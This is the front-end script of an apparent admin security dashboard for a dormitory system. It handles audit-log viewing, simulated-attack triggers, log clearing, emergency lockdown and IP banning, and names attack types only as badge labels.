function openThreatAnalysis(threat) {
    selectedThreat.value = threat;
    showThreatModal.value = true;
}

function openLogDetail(log) {
    selectedAuditLog.value = log;
    showLogDetailModal.value = true;
}

function openSimulateModal() {
    simulateType.value = 'SQL_INJECTION';
    showSimulateModal.value = true;
}

async function runSimulateAttack() {
    simulateRunning.value = true;
    try {
        const res = await api.post('/super-admin/audit-logs/simulate-attack', {
            type: simulateType.value,
        });
        toast.success(res.message || 'Simulated attack captured');
        showSimulateModal.value = false;
        await fetchAuditData();
        if (res.log) {
            openThreatAnalysis(res.log);
        }
    } catch (err) {
        toast.error(err.data?.message || 'Failed to execute attack simulation');
    } finally {
        simulateRunning.value = false;
    }
}

async function submitClearLogs() {
    modalSaving.value = true;
    try {
        const res = await api.delete('/super-admin/audit-logs', {
            params: {
                keep_attacks: clearLogsForm.keep_attacks,
                older_than_days: clearLogsForm.older_than_days,
            },
        });
        toast.success(res.message || 'Audit logs cleared');
        showClearLogsModal.value = false;
        await fetchAuditData();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to clear logs');
    } finally {
        modalSaving.value = false;
    }
}

function timeAgo(dateStr) {
    if (!dateStr) return '—';
    try {
        const diff = Math.floor((new Date() - new Date(dateStr)) / 1000);
        if (diff < 60) return `${Math.max(1, diff)}s ago`;
        if (diff < 3600) return `${Math.floor(diff / 60)}m ago`;
        if (diff < 86400) return `${Math.floor(diff / 3600)}h ago`;
        return `${Math.floor(diff / 86400)}d ago`;
    } catch {
        return dateStr;
    }
}

function copyToClipboard(text) {
    if (!text) return;
    navigator.clipboard?.writeText(text);
    toast.success('Copied payload to clipboard');
}

function getAttackBadgeClass(type) {
    switch (type) {
        case 'SQL_INJECTION': return 'bg-rose-500/10 text-rose-700 dark:text-rose-300 border-rose-300/40';
        case 'XSS': return 'bg-amber-500/10 text-amber-700 dark:text-amber-300 border-amber-300/40';
        case 'PATH_TRAVERSAL': return 'bg-purple-500/10 text-purple-700 dark:text-purple-300 border-purple-300/40';
        case 'COMMAND_INJECTION': return 'bg-red-500/10 text-red-700 dark:text-red-300 border-red-300/40';
        case 'BRUTE_FORCE': return 'bg-orange-500/10 text-orange-700 dark:text-orange-300 border-orange-300/40';
        case 'UNAUTHORIZED_ACCESS': return 'bg-indigo-500/10 text-indigo-700 dark:text-indigo-300 border-indigo-300/40';
        case 'MALICIOUS_SCANNER': return 'bg-cyan-500/10 text-cyan-700 dark:text-cyan-300 border-cyan-300/40';
        default: return 'bg-slate-500/10 text-slate-700 dark:text-slate-300 border-slate-300/40';
    }
}

function getRoleBadgeClass(role) {
    switch (role) {
        case 'super_admin': return 'bg-rose-50 text-rose-700 dark:bg-rose-950/40 dark:text-rose-300 border border-rose-200 dark:border-rose-900/50';
        case 'admin': return 'bg-violet-50 text-violet-700 dark:bg-violet-950/40 dark:text-violet-300 border border-violet-200 dark:border-violet-900/50';
        case 'leader': return 'bg-sky-50 text-sky-700 dark:bg-sky-950/40 dark:text-sky-300 border border-sky-200 dark:border-sky-900/50';
        case 'student': return 'bg-emerald-50 text-emerald-700 dark:bg-emerald-950/40 dark:text-emerald-300 border border-emerald-200 dark:border-emerald-900/50';
        default: return 'bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-400';
    }
}

// ── Active Defense & Firewall API Handlers ──────────────────────────────────
async function fetchDefenseData() {
    defenseLoading.value = true;
    try {
        const res = await api.get('/super-admin/security/defense');
        if (res.config) {
            defenseConfig.value = { ...defenseConfig.value, ...res.config };
        }
        bannedIps.value = res.banned_ips || [];
        if (res.stats) {
            defenseStats.value = res.stats;
        }
    } catch (err) {
        console.error('Failed to load defense settings', err);
    } finally {
        defenseLoading.value = false;
    }
}

async function saveDefenseConfig() {
    defenseSaving.value = true;
    try {
        const res = await api.put('/super-admin/security/defense', defenseConfig.value);
        if (res.config) {
            defenseConfig.value = { ...defenseConfig.value, ...res.config };
        }
        toast.success(res.message || 'Firewall configuration updated successfully');
        await fetchDefenseData();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to update firewall configuration');
    } finally {
        defenseSaving.value = false;
    }
}

async function toggleLockdown() {
    const isActivating = !defenseConfig.value.emergency_lockdown;
    const confirmed = await confirm({
        title: isActivating ? '🚨 បើក DEFCON 1 EMERGENCY LOCKDOWN?' : 'បញ្ឈប់ Emergency Lockdown?',
        message: isActivating
            ? 'តើអ្នកប្រាកដជាចង់ចាក់សោរប្រព័ន្ធទាំងស្រុងមែនទេ? រាល់ Request ពី Student, Leader, និង Admin នឹងត្រូវកាត់ផ្ដាច់ (HTTP 503) ភ្លាមៗ។ មានតែ Super Admin ប៉ុណ្ណោះដែលអាចប្រើប្រាស់បាន។'
            : 'តើអ្នកចង់បញ្ឈប់ការចាក់សោរ និងបើកប្រព័ន្ធឱ្យអ្នកប្រើប្រាស់ទូទៅដំណើរការធម្មតាឡើងវិញមែនទេ?',
        confirmText: isActivating ? 'ចាក់សោរឥឡូវនេះ (Lockdown)' : 'បើកប្រព័ន្ធធម្មតា (Deactivate)',
        confirmVariant: isActivating ? 'danger' : 'primary',
    });

    if (!confirmed) return;

    defenseConfig.value.emergency_lockdown = isActivating;
    await saveDefenseConfig();
}

async function submitBanIp() {
    banIpSaving.value = true;
    banIpError.value = '';
    try {
        const res = await api.post('/super-admin/security/ban-ip', {
            ip_address: banIpForm.ip_address.trim(),
            reason: banIpForm.reason.trim(),
            hours: banIpForm.hours,
        });
        toast.success(res.message || `IP ${banIpForm.ip_address} has been jailed`);
        showBanIpModal.value = false;
        banIpForm.ip_address = '';
        banIpForm.reason = '';
        banIpForm.hours = 24;
        await fetchDefenseData();
    } catch (err) {
        banIpError.value = err.data?.message || 'Failed to ban IP address';
    } finally {
        banIpSaving.value = false;
    }
}

async function handleUnbanIp(ip) {
    const confirmed = await confirm({
        title: `ដោះលែង និងលុបឈ្មោះ IP ${ip}?`,
        message: 'តើអ្នកប្រាកដជាចង់ដោះលែង IP នេះឱ្យអាចចូលប្រើប្រាស់ប្រព័ន្ធវិញមែនទេ?',
        confirmText: 'ដោះលែង (Unban)',
        confirmVariant: 'primary',
    });

    if (!confirmed) return;

    try {
        const res = await api.delete(`/super-admin/security/ban-ip/${encodeURIComponent(ip)}`);
        toast.success(res.message || `IP ${ip} has been unbanned`);
        await fetchDefenseData();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to unban IP');
    }
}

async function rebanIp(ban) {
    try {
        const res = await api.post('/super-admin/security/ban-ip', {
            ip_address: ban.ip_address,
            reason: ban.reason || 'Re-jailed by Super Admin',
            hours: 24,
        });
        toast.success(res.message || `IP ${ban.ip_address} jailed`);
        await fetchDefenseData();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to re-ban IP');
    }
}

async function testDefenseInterception() {
    simulateRunning.value = true;
    try {
        const res = await api.post('/super-admin/audit-logs/simulate-attack', {
            scenario: 'SQL_INJECTION',
        });
        toast.success('🛡️ GSCDorm Shield Intercepted: Exploit payload analyzed and neutralized with HTTP 403!');
        await fetchDefenseData();
        await fetchAuditStats();
    } catch (err) {
        toast.error(err.data?.message || 'Failed to run test');
    } finally {
        simulateRunning.value = false;
    }
}
</script>
